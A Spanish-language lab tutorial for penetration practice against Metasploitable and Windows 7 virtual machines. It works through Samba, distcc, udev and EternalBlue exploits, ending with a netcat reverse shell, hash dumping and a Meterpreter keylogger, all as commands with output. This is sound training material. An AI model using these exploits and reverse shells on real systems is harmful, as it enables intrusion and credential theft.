# Info

**Hacking a Sistema Operativo**

**Hacking a servicio SAMBA**

Levante la máquina virtual Kali Linux con la interfaz de red en modo Red NAT

Instale la máquina virtual Metasploitable con la interfaz de red en modo Red NAT

Levante la aplicación Metasploit en su máquina Kali con el comando:
```
msfconsole
```

Realice un mapping de servicios de la maquina Metasploitable con el comando:
```
nmap {Direccion_IP}

PORT     STATE SERVICE
22/tcp   open  ssh
23/tcp   open  telnet
25/tcp   open  smtp
53/tcp   open  domain
80/tcp   open  http
111/tcp  open  rpcbind
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
512/tcp  open  exec
513/tcp  open  login
514/tcp  open  shell
1099/tcp open  rmiregistry
1524/tcp open  ingreslock
2049/tcp open  nfs
2121/tcp open  ccproxy-ftp
3306/tcp open  mysql
5432/tcp open  postgresql
5900/tcp open  vnc
6000/tcp open  x11
6667/tcp open  irc
8009/tcp open  ajp13
8180/tcp open  unknown

MAC Address: 08:00:27:41:ED:EB (Oracle Virtualbox virtual NIC)

Nmap Done: 1 IP address (1 host up) scanned in 6.89 seconds
```

Confirme que tiene un servicio activo en el puerto 445 y realice un footprinting con el siguiente comando:
```
nmap –sV –p 445 {DIRECION_IP}

Starting Nmap 7.25BETA1 ( https://nmap.org ) at 2017-05-25 13:57 UTC
Nmap scan report for {DIRECCION_IP}
Host is up (0.0038s latency).

PORT     STATE SERVICE     VERSION
445/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)

MAC Address: 08:00:27:41:ED:EB (Oracle Virtualbox virtual NIC)
```

Realice el reconocimiento del servicio SMB utilizando el auxiliar de Metasploit
```
use auxiliary/scanner/smb/smb_version

set rhosts {DIRECCION_IP}

run

[*] {DIRECCION_IP}:445    - Host could not be identified: Unix (Samba 3.0.20-Debian)
[*] Scanned 1 of 1 hosts (100% Complete)
```

Encuentre una vulnerabilidad que contenga un exploit para el servicio descubierto, ejemplo, [CVE-2007-2447](https://www.cve.org/CVERecord?id=CVE-2007-2447)

Encuentre el exploit de la vulnerabilidad 2007-2447 con el siguiente comando
```
search cve:2007-2447
```

Cargue el exploit encontrado con el comando:
```
use exploit/multi/samba/usermap_script
```

Configure los siguientes parámetros:
- `set rhosts {DIRECCION_IP}`
- `set rport 445`

Revise los payloads disponibles con el comando
```
show payloads
```

Seleccione el payload con el comando
```
set payload cmd/unix/reverse
```

Seleccione las siguientes opciones:
```
set lhost {DIRECCION_IP_KALI}
```

Ejecute el exploit con el comando:
```
exploit

[*] Started reverse TCP double handler on {DIRECCION_IP}
[*] ...
[*] Command shell session 1 opened ({DIRECCION_IP}:4444 -> {DIRECCION_IP}:33162) at...
```

Valide a través de algún comando Linux que está conectado a la interfaz de comando del servidor sin autenticación.
```
uname -a

Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686 GNU/Linux

whoami

root
```

**Hacking con escalamiento de privilegios**

Realice un footprinting al puerto de servicio 3632 en la maquina Metasploitable
```
nmap -p 3632 -sV {DIRECCION_IP}

PORT     STATE SERVICE VERSION
3632/tcp open  distccd distccd v1 ((GNU) 4.2.4 (Ubuntu 4.2.4-1ubuntu4))
```

Ejecute la aplicación msfconsole en su máquina Kali y busque un exploit asociado al servicio mencionado.
```
search distcc

Name                           Disclosure Date  Rank       Description
----                           ---------------  ----       -----------
exploit/unix/misc/distcc_exec  2002-02-01       excellent  DistCC Daemon Command Execution
```

Cargue el exploit encontrado
```
use exploit/unix/misc/distcc_exec
```

Configure los parámetros correspondientes
```
set rhost {DIRECCION_IP}
```

Cargue el payload seleccionado
```
set payload cmd/unix/reverse
```

Configure los parámetros adicionales
```
set lhost {DIRECCION_IP_KALI}

set lport 4444
```

Ejecute el exploit confirme el usuario con el cual está conectado.
```
exploit

[*] Started reverse TCP double handler on {DIRECCION_IP}
[*] ...
[*] Command shell session 1 opened
```

Confirme con algún comando la conexión remota:
```
uname -a

Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686 GNU/Linux

whoami

daemon
```

**Escalamiento de privilegios en Linux**

De la sesión anterior, confirme la versión del servicio “udev”
```
ps -ef | grep udev

root    2434    1  0  09:34 ?     00:00:01 /sbin/udevd --daemon
```

Version de udev
```
udevadm --version

117
```

Busque en el sitio CVE una vulnerabilidad de este servicio que permita realizar el escalamiento de privilegios.
- Vendor: Kernel
- Product: udev

Seleccione la vulnerabilidad encontrada
- CVE: 2009-1185

Busque el exploit asociado en el sitio [Exploit-DB](https://www.exploit-db.com/) y bájelo a su disco local en Kali | [Exploit-DB - ID 8572](https://www.exploit-db.com/exploits/8572)

Cree un directorio en el home del servidor web
```
mkdir /var/www/html/share
```

Ve a las descargas
```
cd ~/Downloads
```

Copie el exploit a dicho directorio
```
cp 8572.c /var/www/html/share
```

Levante el servicio web de apache
```
service apache2 start

service apache2 status
```

Baje el exploit a la maquina victima con el siguiente comando:
```
wget http://{IP-KALI}/share/8572.c
```

Compile el exploit con el siguiente comando y confirme la operación
```
gcc 8572.c -o exploit
```

Cree el script de acuerdo con las instrucciones del exploit
```
echo '#!/bin/sh' > /tmp/run

echo '/bin/netcat -e /bin/sh {IP_KALI} 4455' >> /tmp/run
```

Levante el servicio netcat en su máquina Kali con el siguiente comando:
```
nc -vlp 4455
```

Visualice el PID del servicio udev
```
pd -ef | grep udev

root     2331   1  0 20:48 ?      00:00:00 /sbin/udevd --daemon
```

Ejecute el exploit de acuerdo a las instrucciones
```
./exploit 2330
```

Compruebe la conexión en su servidor Kali
```
{DIRECCION_IP_KALI}: inverse host lookup failed: Unknown host
connect to {DIRECCION_IP} from (UNKNOWN) {DIRECCION_IP_KALI} 40760

uname -a

Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686 GNU/Linux

whoami

root
```

**Hacking en Windows 7**

Iniciar Kali con la interfaz de red en modo Red NAT

Configure el teclado en español
```
setxkbmap -layout latam
```

Ejecute Metasploit con el comando:
```
msfconsole
```

Levante la máquina Windows 7 con la interfaz de red en modo Red NAT y visualice su dirección IP
- IP: 10.0.2.10
- Mask: 255.255.255.0
- Gateway: 10.0.2.1

Busque el auxiliar para chequear la vulnerabilidad
```
search ms17-010
```

Cargue el exploit y configúrelo con los parámetros de la máquina Windows 7
```
use auxiliary/scanner/smb/smb_ms17_010
```

Carga los paremetros
```
set RHOSTS 10.0.2.10
```

Ejecute el auxiliar y confirme que el servidor es vulnerable
```
run

[+] 10.0.2.9:445   - Host is likely VULNERABLE to MS17-010! (Windows 7 Professional 7601 SP1)
```

Cargue el exploit de EternalBlue
```
use exploit/windows/smb/ms17_010_eternalblue
```

Configure los parámetros del servidor Windows 2008
```
set rhost 10.0.2.10

set payload windows/x64/meterpreter/reverse_tcp

set lhost 10.0.2.7
```

Ejecute el exploit
```
exploit
```

Genere la evidencia de la explotación
```
sysinfo

Computer        : VICTIMA-PC
OS              : Windows 7 (Build 7601, SP1)
Architecture    : x64
System Language : es_CL
Domain          : WORKGROUP
Logged On Users : 2
Meterpreter     : x64/windows

---
getuid

Server Username: NT AUTHORITY\SYSTEM
```

Revisa las contraseñas
```
run hashdump

[!] Meterpreter scripts are deprecated. Try post/windows/gather/smart_hashdump.
[*] Obtaining the boot key
[*] Calculating the hboot key using SYSKEY a66xxxxxxxxxxxxxx
[*] Obtaining the user list and keys...
[*] Decrypting user keys...
[*] Dumping password hints...

No users with password hints on this system

[*] Dumping password hashes...

Administrator:500:aaxxxxxxxxxx:xxxxxx:::

Invitado:501:ssdxxxxxxxxxxxx:xxxxxxxxxxxx:::

Juanito:1002:aadxxxxxxxxxxxx:xxxxxxxxxxxxx:::
```

Inicie el browser en la maquina victima Windows 7 y ejecute el siguiente comando en la consola de Meterpreter
```
ps

Windows\system32\taskhost.exe
 2172  636  iexplore.exe   x86  1    Victima-PC\Victima   C:\Program Files (x86)\Internet Explorer\iexplorer.exe
 2344  2172  iexplore.exe  x86  1    Victima-PC\Victima   C:\Program Files (x86)\Internet Explorer\iexplorer.exe
```

Realice la migración al proceso de Internet Explorer
```
migrate 2344

[*] Migrating from 1088 to 2344...
[*] Migration completed succesfully.
```

Active el keylogger con el siguiente comando
```
keyscan_start

Starting the keystroke sniffer ...
```

Desde la máquina Windows 7, conéctese al sitio Altoro Mutual y realice el login del usuario
- `http://www.altoromutual.com/bank/login.aspx` e ingresa un usuario y contraseña de prueba

Obtenga las credenciales del usuario mediante Kali
